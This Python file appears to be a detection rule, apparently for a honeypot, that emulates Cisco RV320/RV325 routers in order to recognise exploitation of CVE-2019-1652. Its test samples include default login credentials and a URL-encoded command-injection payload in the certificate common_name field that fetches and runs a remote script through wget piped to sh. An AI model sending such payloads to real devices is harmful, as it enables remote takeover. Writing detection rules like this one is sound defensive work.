import secrets
from detection.rules.rule import Rule, Route, Extract, Resp, Sample, LOGIN

EXPLOIT_OK_RESPONSE = b"<meta http-equiv=refresh content='2; url=/my_certificate.htm'>"


class Cve_2019_1652(Rule):

    cve = "CVE-2019-1652"
    description = "Cisco RV320 and RV325 unauthenticated remote code execution"
    tags = ('kev', 'iot', 'rce')
    routes = (
        Route('POST', path='/cgi-bin/userLogin.cgi', verdict=LOGIN,
              user=Extract('form', 'username'), password=Extract('form', 'password')),
        Route('POST', regex=r'^/certificate_handle2?\.htm\?type=\d',
              extract=Extract('form', 'common_name', regex=r"'\$\((.*)\)'"),
              response=Resp(body=EXPLOIT_OK_RESPONSE)),
    )
    keywords = ('Cisco Small Business', 'RV320', 'RV325')
    samples = (
        Sample('POST', '/cgi-bin/userLogin.cgi', body='username=cisco&password=cisco', expect=LOGIN),
        Sample('POST', '/certificate_handle2.htm?type=4',
               body='page=self_generator.htm&totalRules=1&type=4&KeySize=512&valid_days=30'
                    '&common_name=%27%24%28wget%20http%3A%2F%2F203.0.113.5%2Fx%20-O%20-%7Csh%29%27',
               command='wget http://203.0.113.5/x -O -|sh'),
    )

    def build_report(self, request, route):
        report = super().build_report(request, route)
        if route.verdict is LOGIN:  # The exploit needs a session cookie to continue
            report.response_headers = {'Set-Cookie': f'mlap={secrets.token_hex(16)}; path=/'}
        return report
